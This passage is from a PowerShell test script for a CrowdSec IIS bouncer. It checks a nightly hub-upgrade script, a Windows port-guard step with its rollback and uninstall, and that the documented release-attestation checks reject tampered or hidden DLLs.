        $out = & { $ErrorActionPreference = 'Continue'; & "$env:windir\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -ExecutionPolicy Bypass -File "$tmp\run.ps1" $a[0] $a[1] $a[2] $a[3] 2>$null }
        $got = (@("$LASTEXITCODE") + @($out | Where-Object { $_ -cmatch '^(STOP|START|WAITED|KILL|EVENT)\b' })) -join ' '
        if ($got -ceq $c[2]) { "ok   hub script: $($c[0])" } else { $fail++; "FAIL hub script, $($c[0]): got '$got', want '$($c[2])'" }
        [IO.File]::Delete($longFile)
        if ($c[0] -like 'log folder*') { [IO.Directory]::Delete("$tmp\cs\log"); [IO.Directory]::CreateDirectory("$tmp\cs\log") | Out-Null }
    }
    # Several nights: a run that ended between the upgrade and the restart, whatever the reason, is made up for once, and only once.
    [IO.File]::Delete("$tmp\cs\config\config.yaml.local")
    $restart = 'STOP START EVENT 1005 Information CrowdSec was restarted'
    foreach ($c in @(
        @('the first after an install, nobody knows what CrowdSec runs', @('none 0 0 ok', 'none 0 0 ok'), "0 $restart|0"),
        @('an upgrade that fails', @('none 0 0 ok', 'upgrade avail 0 ok', 'none 1 0 ok', 'none 0 0 ok'), "0 $restart|1 EVENT 1005 Error cscli hub upgrade|0 $restart|0"),
        @('the record cannot be written', @('none 0 0 ok', 'READONLY', 'none 1 0 ok', 'none 0 0 ok', 'WRITABLE', 'none 0 0 ok', 'none 0 0 ok'), "0 $restart|1 EVENT 1005 Error CrowdSec was not|1 EVENT 1005 Error CrowdSec was not|0 $restart|0"),
        @('AppSec did not listen', @('none 1 0 silent', 'none 0 0 ok', 'none 0 0 ok'), "1 STOP START EVENT 1005 Error CrowdSec was restarted,|0 $restart|0"),
        @('a bad config on the night of the upgrade', @('none 1 1 ok', 'none 0 0 ok', 'none 0 0 ok'), "1 EVENT 1005 Error crowdsec -t rejects|0 $restart|0"),
        @('an upgrade by hand', @('none 0 0 ok', 'upgrade 0 0 ok', 'BYHAND', 'none 0 0 ok', 'none 0 0 ok'), "0 $restart|1 EVENT 1005 Error cscli hub upgrade|0 $restart|0"),
        @('CrowdSec did not start', @('none 1 0 dead', 'none 0 0 ok', 'none 0 0 ok'), "1 STOP START EVENT 1005 Error CrowdSec did not|0 $restart|0"),
        @('no list for two nights', @('none 0 0 ok', 'list 1 0 ok', 'list 0 0 ok', 'none 0 0 ok', 'none 0 0 ok'), "0 $restart|1 EVENT 1005 Error cscli hub list|1 EVENT 1005 Error cscli hub list|0 $restart|0"))) {
        Remove-Item "$tmp\new", "$tmp\hub-loaded.txt" -ErrorAction SilentlyContinue
        $got = foreach ($night in $c[1]) {
            if ($night -eq 'BYHAND') { Set-Content "$tmp\new" 'x'; continue }
            if ($night -in 'READONLY', 'WRITABLE') { [IO.File]::SetAttributes("$tmp\hub-loaded.txt", $(if ($night -eq 'READONLY') { 'ReadOnly' } else { 'Normal' })); continue }
            $a = $night -split ' '
            $out = & { $ErrorActionPreference = 'Continue'; & "$env:windir\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -ExecutionPolicy Bypass -File "$tmp\run.ps1" $a[0] $a[1] $a[2] $a[3] 2>$null }
            (@("$LASTEXITCODE") + @($out | Where-Object { $_ -cmatch '^(STOP|START|WAITED|KILL|EVENT)\b' })) -join ' '
        }
        if (($got -join '|') -ceq $c[2]) { "ok   hub script, several nights: $($c[0])" } else { $fail++; "FAIL hub script, several nights, $($c[0]): got '$($got -join '|')', want '$($c[2])'" }
    }
    # The first run has locked the folder. With -KeepCrowdsecAcl the script leaves it alone; the default entries are then no finding, and other files still are.
    $keepOk = -not (Get-Acl -LiteralPath "$tmp\cs").GetSecurityDescriptorSddlForm('Access').Contains('CO)')
    New-CrowdsecTree "$tmp\cs2"; $CrowdsecRoot = "$tmp\cs2"; $locked = $false; $hubUrl = ''
    $was = (Get-Acl -LiteralPath "$tmp\cs2").Sddl
    Set-Content "$tmp\hub.ps1" -Encoding UTF8 (& ([scriptblock]::Create($hubStr[0].Extent.Text)))
    Remove-Item "$tmp\new", "$tmp\hub-loaded.txt" -ErrorAction SilentlyContinue
    $out = & { $ErrorActionPreference = 'Continue'; & "$env:windir\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -ExecutionPolicy Bypass -File "$tmp\run.ps1" none 1 0 squat 2>$null }
    if ($LASTEXITCODE -eq 0 -and $keepOk -and "$out" -cmatch 'EVENT 1005 Information' -and (Get-Acl -LiteralPath "$tmp\cs2").Sddl -ceq $was) { 'ok   hub script locks CrowdSec''s folder, and not with -KeepCrowdsecAcl' }
    else { $fail++; "FAIL hub script with -KeepCrowdsecAcl and -AllowOtherAppsecProcess (exit $LASTEXITCODE, locked before: $keepOk): $out" }
    Remove-Item -LiteralPath $tmp -Recurse
}

# 12. The port guard. Only for an AppSec that is the CrowdSec service itself: any other would be locked out of its port.
if ($fns['Get-GuardProgram']) {
    $cs = 'C:\Program Files\CrowdSec\crowdsec.exe'; $AllowOtherAppsecProcess = $false
    $got = foreach ($c in @('http://127.0.0.1:7422/', 'LocalSystem', "`"$cs`" -c `"C:\x\crowdsec.exe`""), @('http://localhost:7422/', 'NT AUTHORITY\SYSTEM', "$cs -c x"), @('http://[::1]:7422/', 'LocalSystem', 'd:\cs\CrowdSec.EXE'),
        @('http://127.0.0.1:7422/', 'LocalSystem', "`"$cs`"", $true), @('https://127.0.0.1:7422/', 'LocalSystem', $cs), @('http://192.0.2.1:7422/', 'LocalSystem', $cs), @('http://127.0.0.1:7422/', '.\svc', $cs),
        @('http://127.0.0.1:7422/', 'LocalSystem', "`"C:\nssm.exe`" $cs"), @('http://127.0.0.1:7422/', 'LocalSystem', 'crowdsec.exe'), @('http://127.0.0.1:7422/', $null, $null)) {
        & { function Get-NetIPAddress { }; function Get-CimInstance { if ($c[1]) { [pscustomobject]@{ StartName = $c[1]; PathName = $c[2] } } }
            $AllowOtherAppsecProcess = [bool]$c[3]; $p, $why = Get-GuardProgram $c[0]; if ($p) { "$p$why" } else { "-$(($why -split ' ')[-1])" } }
    }
    if (($got -join '|') -ceq "$cs|$cs|d:\cs\CrowdSec.EXE|--AllowOtherAppsecProcess|-server|-server|-SYSTEM|-crowdsec.exe|-crowdsec.exe|-service") { 'ok   install.ps1 makes a port guard only for the CrowdSec service on plain http here' }
    else { $fail++; "FAIL Get-GuardProgram: $($got -join '|')" }
}
# The step in the transaction and its rollback, with stand-ins for Windows' filters, the listener and AppSec's answer.
$gdAll = @($tx.Body.Statements | ForEach-Object { $_.Extent.Text })
$gdAt = [array]::IndexOf($gdAll, '$guardProgram, $noGuard = Get-GuardProgram $AppsecUrl')
$gdUndo = $tx.Finally.Find({ param($n) $n -is [System.Management.Automation.Language.IfStatementAst] -and $n.Clauses[0].Item1.Extent.Text -eq '$guardTouched -and $configRestored' }, $true)
if ($gdAt -lt 0 -or -not $gdUndo -or -not $fns['Test-GuardDll']) { $fail++; 'FAIL install.ps1: the port guard step or its rollback not found' }
else {
    $step = $gdAll[$gdAt..($gdAt + 4)] -join "`n"
    $new = [Text.Encoding]::ASCII.GetBytes('MZ AddPortGuard'); $oldDll = [Text.Encoding]::ASCII.GetBytes('MZ')
    $dst = [IO.Path]::GetTempFileName()
    # name, program, earlier guard, bytes of this run's and of the installed DLL, what fails
    $got = foreach ($c in @('first', 'C:\cs.exe', $null, $new, $null, ''), @('rerun', 'C:\cs.exe', @(7422, 'C:\cs.exe'), $new, $new, ''), @('moved, other port', 'C:\cs.exe', @(7000, 'D:\old.exe'), $new, $new, ''),
        @('CrowdSec down', 'C:\cs.exe', $null, $new, $null, 'down'), @('port just taken', 'C:\cs.exe', @(7000, 'D:\old.exe'), $new, $null, 'foreign'), @('CrowdSec locked out', 'C:\cs.exe', $null, $new, $null, 'lockout'),
        @('cannot add', 'C:\cs.exe', $null, $new, $null, 'add'), @('no filtering engine', 'C:\cs.exe', $null, $new, $null, 'get'), @('not wanted', '', $null, $new, $null, ''), @('not wanted any more', '', @(7422, 'C:\cs.exe'), $new, $new, ''),
        @('not wanted, no filtering engine', '', $null, $new, $null, 'get'), @('going back', 'C:\cs.exe', $null, $oldDll, $new, ''), @('gone back', 'C:\cs.exe', $null, $oldDll, $oldDll, '')) {
        & {
            $script:guard = $c[2]; $mode = $c[5]; $script:asked = 0
            function Get-GuardProgram { $c[1]; 'why' }
            function Get-PortGuard([byte[]]$DllBytes) { if ($mode -eq 'get' -or $DllBytes.Count -lt 5) { throw 'BFE' }; $script:guard }
            function Set-PortGuard([int]$Port, [string]$Program) { if ($mode -eq 'add' -and $Port) { throw 'x' }; $script:guard = if ($Port) { $Port, $Program } }
            function Get-AppsecStatus { $script:asked++; if ($mode -eq 'down' -or ($mode -eq 'lockout' -and $script:asked -gt 1)) { 0 } else { 401 } }
            function Get-AppsecListener { if ($mode -eq 'foreign') { 'crowdsec', 'PID 7 (x)' } elseif ($mode -ne 'down') { 'crowdsec' } }
            $AppsecUrl = 'http://127.0.0.1:7422/'; $guardTouched = $false; $prevGuard = $null; $configRestored = $true; $failed = @()
            if ($c[4]) { [IO.File]::WriteAllBytes($dst, $c[4]) } else { Remove-Item -LiteralPath $dst -ErrorAction SilentlyContinue }
            $Targets = @(@{ bytes = $c[3]; dst = $dst })
            $r = try { $o = . ([scriptblock]::Create($step)) 3>&1 6>&1 | Out-String -Width 4096; if ($o -match 'left as|not looked at|Could not check') { 'warned' } elseif ($o -match 'No port guard: why\.( Removed the one)?') { "none$($Matches[1])" } else { 'on' } }
                 catch { if ("$_" -match 'Another process took') { 'foreign' } elseif ("$_" -match 'no longer does') { 'lockout' } elseif ("$_" -match 'cannot be added: BFE .*-AllowOther') { 'no engine' } else { "$_" } }
            $during = "$script:guard"
            . ([scriptblock]::Create($gdUndo.Extent.Text)) 3>$null
            "$($c[0])=$r [$during] back [$script:guard]$($failed.Count)"
        }
    }
    Remove-Item -LiteralPath $dst -ErrorAction SilentlyContinue
    $want = 'first=on [7422 C:\cs.exe] back []0', 'rerun=on [7422 C:\cs.exe] back [7422 C:\cs.exe]0', 'moved, other port=on [7422 C:\cs.exe] back [7000 D:\old.exe]0', 'CrowdSec down=on [7422 C:\cs.exe] back []0',
        'port just taken=foreign [7422 C:\cs.exe] back [7000 D:\old.exe]0', 'CrowdSec locked out=lockout [7422 C:\cs.exe] back []0', 'cannot add=x [] back []0', 'no filtering engine=no engine [] back []0', 'not wanted=none [] back []0',
        'not wanted any more=none Removed the one [] back [7422 C:\cs.exe]0', 'not wanted, no filtering engine=warned [] back []0', 'going back=on [7422 C:\cs.exe] back []0', 'gone back=warned [] back []0'
    $diff = @(for ($i = 0; $i -lt $want.Count; $i++) { if (@($got)[$i] -cne $want[$i]) { "$(@($got)[$i]) (want $($want[$i]))" } })
    # An earlier guard that cannot come back is reported with its port and program.
    $left = & { function Set-PortGuard { throw 'gone' }; $guardTouched = $configRestored = $true; $prevGuard = 7000, 'D:\old.exe'; $failed = @(); . ([scriptblock]::Create($gdUndo.Extent.Text)) 3>$null; "$failed" }
    if (-not $diff -and $left -match 'D:\\old\.exe on TCP port 7000.*rerun install\.ps1' -and $evKeepIf.Extent.Text -match 'if \(\$guardTouched\) \{ \$failed \+=') { 'ok   install.ps1 sets the port guard, stops for a process that has the port or a CrowdSec it locks out, and puts the earlier guard back' }
    else { $fail++; "FAIL install.ps1 port guard step: $($diff -join ' ;; '); not restored: $left" }
    # Before the key exists and before anything else changes; and the copy of the DLL goes after the rollback used it.
    if ($gdAt -eq 2 -and $iText.IndexOf('Remove-Item -LiteralPath $GuardDll') -in $gdUndo.Extent.EndOffset..$tx.Finally.Extent.EndOffset -and $iText -match '(?m)^\$GuardDll = "\$\(\$Targets\[0\]\.dst\)\.guard"' -and $iText -notmatch 'GuardDll[^\r\n]*\$SourceDir') { 'ok   install.ps1 sets the port guard first and deletes its copy of the DLL last' }
    else { $fail++; "FAIL install.ps1: the port guard must be the transaction's first change (statement $gdAt), its DLL copy deleted after the rollback" }
}
# The native call: compiled in a folder of our choice, a DLL that fails is named, let go of and can be deleted. (check-binary.ps1 calls the real DLL.)
$codeAst = $top | Where-Object { $_ -is [System.Management.Automation.Language.AssignmentStatementAst] -and $_.Left.Extent.Text -eq '$GuardCode' }
$rmGuard = $uAst.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq 'Remove-PortGuard' }, $true)
if (-not $codeAst -or -not $rmGuard) { $fail++; 'FAIL $GuardCode not found in install.ps1, or Remove-PortGuard in uninstall.ps1' }
else {
    . ([scriptblock]::Create($codeAst.Extent.Text))
    $WinDir = Join-Path ([IO.Path]::GetTempPath()) "gd-$([guid]::NewGuid())"
    New-Item -ItemType Directory $WinDir | Out-Null
    $GuardDll = "$WinDir\x.dll.guard"; $tmpWas = $env:TMP
    $script:tmpUsed = @()
    $got = & {
        function Add-Type { param($TypeDefinition) $script:tmpUsed += $env:TMP; Microsoft.PowerShell.Utility\Add-Type -TypeDefinition $TypeDefinition }
        foreach ($b in [IO.File]::ReadAllBytes($dll.FullName), [byte[]](1, 2)) {  # a DLL without the guard, not a DLL. Twice: a rerun in the same session
            try { "got $(Get-PortGuard $b)" } catch { [int]($_.Exception.InnerException -is [ComponentModel.Win32Exception]) }
            [IO.File]::Delete($GuardDll); [int](Test-Path -LiteralPath $GuardDll) }
        # uninstall.ps1's removal with other keys, so that no real guard goes: nothing there is no error. Without elevation Windows may refuse to look.
        . ([scriptblock]::Create($rmGuard.Extent.Text.Replace('6d0e3f4b-52c7', '00000000-52c7')))
        foreach ($i in 1, 2) { try { Remove-PortGuard; 'ok' } catch { if ("$_" -eq 'error 0x00000005') { 'denied' } else { "$_" } } }
    }
    $admin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    $rmWant = if ($admin -or $got[-1] -eq 'ok') { 'ok' } else { 'denied' }
    if (($got -join ',') -eq "1,0,1,0,$rmWant,$rmWant" -and $script:tmpUsed.Count -eq 4 -and -not @($script:tmpUsed -ne $WinDir) -and $env:TMP -ceq $tmpWas) { "ok   both scripts call Windows' filters, compile outside TEMP and leave no file loaded (removal: $rmWant)" }
    else { $fail++; "FAIL native port guard calls (no guard in the DLL, deleted, no DLL, deleted, uninstall twice): $($got -join ','), TMP: $($script:tmpUsed -join ',')" }
    Remove-Item -LiteralPath $WinDir -Recurse -Force
    Remove-Variable WinDir
    # The same keys as the C++ code, which adds what uninstall.ps1 deletes.
    $gCpp = [IO.File]::ReadAllText((Join-Path $root 'src\port_guard.cpp'))
    $k = [regex]::Match($gCpp, 'kPortGuardSublayer = \{0x(\w{8}), 0x(\w{4}), 0x(\w{4}), \{0x(\w\w), 0x(\w\w), 0x(\w\w), 0x(\w\w), 0x(\w\w), 0x(\w\w), 0x(\w\w), 0x(\w)0\}\};').Groups
    $key = "$($k[1])-$($k[2])-$($k[3])-$($k[4])$($k[5])-$(-join $k[6..11])"
    if ($rmGuard.Extent.Text.Contains("[guid]`"$key`$n`"") -and $gCpp -match 'kFilters = 8;' -and $rmGuard.Extent.Text -match 'foreach \(\$n in 1\.\.8 \+ 0\)') { 'ok   uninstall.ps1 deletes the filters port_guard.cpp adds' } else { $fail++; "FAIL uninstall.ps1 must delete the keys of port_guard.cpp ($key, 8 filters)" }
    # Always when the module is unregistered, also with the DLLs gone, and before they go; kept with it. A failure is a leftover (exit code 1).
    $call = $evIf.ElseClause.Statements[0]
    $got = foreach ($c in 'fails', 'works') { & { function Remove-PortGuard { if ($c -eq 'fails') { throw 'error 0x5' } }; $left = @(); . ([scriptblock]::Create($call.Extent.Text)); "$($left.Count)$([int]("$left" -match '^port guard.*error 0x5'))" } }
    if (($got -join ',') -eq '11,00' -and $evIf.Parent -eq $uAst.EndBlock -and $evIf.Extent.EndOffset -lt $uText.IndexOf('foreach ($p in $paths)') -and $evIf.Clauses[0].Item2.Extent.Text -match 'the port guard .*kept: the module is still registered') { 'ok   uninstall.ps1 removes the port guard with the module and reports one it cannot remove' }
    else { $fail++; "FAIL uninstall.ps1 port guard removal (fails, works): $($got -join ',')" }
}

# 10. The release checks of README and docs/installation.md (the zip's is in both and must be the same), run as written with a
#     stand-in gh that refuses files holding 'evil': the zip (it brings the scripts that run elevated) before it is unzipped, and for v0.4.0 the two DLLs install.ps1 takes, with no hidden or extra one beside them.
$readme = (@(foreach ($f in 'README.md', 'docs\installation.md') { [IO.File]::ReadAllText((Join-Path $root $f)) }) -join "`n") -replace '\r\n', "`n"
$blocks = @([regex]::Matches($readme, '(?ms)^```powershell\n(.*?)^```') | ForEach-Object { $_.Groups[1].Value } | Where-Object { $_ -match 'gh attestation verify' })
$zipBlk = @($blocks | Where-Object { $_ -match '(?m)^\$zip = ' } | Select-Object -Unique); $dllBlk = @($blocks | Where-Object { $_ -match '(?m)^\$out = ' })
if ($zipBlk.Count -ne 1 -or $dllBlk.Count -ne 1) { $fail++; 'FAIL README.md, docs/installation.md: one block that verifies the zip (the same in both) and one that verifies the DLLs of v0.4.0' }
else {
    $tmp = Join-Path ([IO.Path]::GetTempPath()) "rd-$([guid]::NewGuid())"
    function gh { if ("$($args[0]) $($args[1])" -ne 'attestation verify') { throw "gh $args" }; $global:LASTEXITCODE = [int]([IO.File]::ReadAllText($args[2]) -match 'evil') }
    function New-Out([string]$At) { New-Item -ItemType Directory "$At\x64", "$At\x86" | Out-Null; foreach ($a in 'x64', 'x86') { Set-Content -LiteralPath "$At\$a\crowdsec-iis-bouncer.dll" 'good' } }
    $got = foreach ($c in 'good', 'evil') {
        New-Item -ItemType Directory "$tmp\$c" | Out-Null
        Set-Content -LiteralPath "$tmp\$c\r.zip" $c
        # A stand-in for unzipping too: only whether it runs counts.
        & { function Expand-Archive { New-Item -ItemType Directory $dir | Out-Null }
            $t = $zipBlk[0] -replace '(?m)^\$zip = .*$', "`$zip = '$tmp\$c\r.zip'" -replace '(?m)^\$dir = .*$', "`$dir = '$tmp\$c\new'"
            try { . ([scriptblock]::Create($t)); $r = "ran $($out.Replace("$tmp\$c", ''))" } catch { $r = 'refused' }
            "$r $(Test-Path "$tmp\$c\new")" }
    }
    $got += foreach ($c in 'good', 'evil', 'hidden', 'moved') {
        $o = "$tmp\dll-$c"; New-Out $o
        if ($c -eq 'evil') { Set-Content "$o\x86\crowdsec-iis-bouncer.dll" 'evil' }
        if ($c -in 'hidden', 'moved') {  # the attested DLLs elsewhere, others where install.ps1 looks
            New-Out "$o\a"
            foreach ($a in 'x64', 'x86') { $p = "$o\$a\crowdsec-iis-bouncer.dll"; if ($c -eq 'moved') { Remove-Item $p } else { Set-Content $p 'evil'; (Get-Item $p).Attributes = 'Hidden' } }
        }
        & { try { . ([scriptblock]::Create(($dllBlk[0] -replace '(?m)^\$out = .*$', "`$out = '$o'"))); 'ran' } catch { 'refused' } }
    }
    Remove-Item function:gh
    # Without gh, typed line by line into a prompt: an error ends only its own line there, and a missing command leaves
    # $LASTEXITCODE as it was. The stand-in's name cannot exist, also where gh is installed.
    New-Out "$tmp\none"
    $typed = "function Expand-Archive { 'UNZIPPED' }`n`$global:LASTEXITCODE = 0`n" + ($zipBlk[0] -replace '(?m)^\$zip = .*$', "`$zip = '$tmp\none\r.zip'" -replace '(?m)^\$dir = .*$', "`$dir = '$tmp\none\new'") +
        "`n`$global:LASTEXITCODE = 0`n" + ($dllBlk[0] -replace '(?m)^\$out = .*$', "`$out = '$tmp\none'") + "`n'END'`n"
    $said = & { $ErrorActionPreference = 'Continue'; $typed -replace '(?m)^(\s*)gh ', '$1gh-not-installed ' | & "$env:windir\System32\WindowsPowerShell\v1.0\powershell.exe" -NoProfile -Command - 2>&1 | Out-String -Width 4096 }
    $refused = @([regex]::Matches($said, '(?m)^(powershell\.exe : )?attestation check failed: ')).Count
    if ($refused -eq 2 -and $said -match '(?m)^END' -and $said -notmatch 'UNZIPPED') { 'ok   the documented check refuses the zip and the DLLs when gh is not installed' } else { $fail++; "FAIL documented check without gh: $refused of 2 blocks refused: $said" }
    Remove-Item -LiteralPath $tmp -Recurse -Force
    if (($got -join ',') -eq 'ran \new\out True,refused False,ran,refused,refused,refused') { 'ok   the documented check verifies the zip before unzipping it, and exactly the DLLs that get installed' }
    else { $fail++; "FAIL documented release check (zip good, evil; DLLs good, evil, hidden, moved): $($got -join ',')" }
}
# Every documented or tested check pins the workflow, the ref and a GitHub-hosted runner; the release job runs the zip's before it unzips.
$ciText = [IO.File]::ReadAllText((Join-Path $root '.github\workflows\ci.yml'))
$verify = @(foreach ($t in $readme, [IO.File]::ReadAllText((Join-Path $root 'SECURITY.md')), $ciText) { [regex]::Matches(($t -replace '\\\r?\n\s*', ''), '(?m)^\s*gh attestation verify.*$') | ForEach-Object { $_.Value } })
$loose = @($verify | Where-Object { $_ -notmatch '--repo (DustyStudy/cs-iis-bouncer|"\$GH_REPO") --signer-workflow (DustyStudy/cs-iis-bouncer|"\$\{?GH_REPO\}?)/\.github/workflows/ci\.yml"? --source-ref "?refs/tags/(<tag>|\$\{?GITHUB_REF_NAME\}?)"? --deny-self-hosted-runners' })
if ($verify.Count -ge 4 -and -not $loose -and $ciText.IndexOf('gh attestation verify "$base.zip"') -in 0..$ciText.IndexOf('unzip -q "$base.zip"')) { 'ok   every gh attestation verify pins workflow, ref and runner, and the release job runs the zip''s' }
else { $fail++; "FAIL gh attestation verify in README.md, docs/installation.md, SECURITY.md and ci.yml: $($verify.Count) found, without all flags: $($loose -join ' ;; ')" }

# test_appsec.cpp covers IoLimit itself; no unit test runs Init.
if ([IO.File]::ReadAllText((Join-Path $root 'src\module.cpp')) -match 'csb::IoLimit limit\(\d+\);[^\r\n]*\r?\n\s*read = ReadConfigFile\(') { 'ok   the module reads its config file under a time limit' }
else { $fail++; 'FAIL src/module.cpp: Init must hold an IoLimit while it reads the config file, or a lock on it blocks every worker process start' }

if ($fail) { "$fail check(s) failed"; exit 1 }
'all script checks passed'
exit 0  # the argv printer leaves $LASTEXITCODE at 1; CI's wrapper would report that
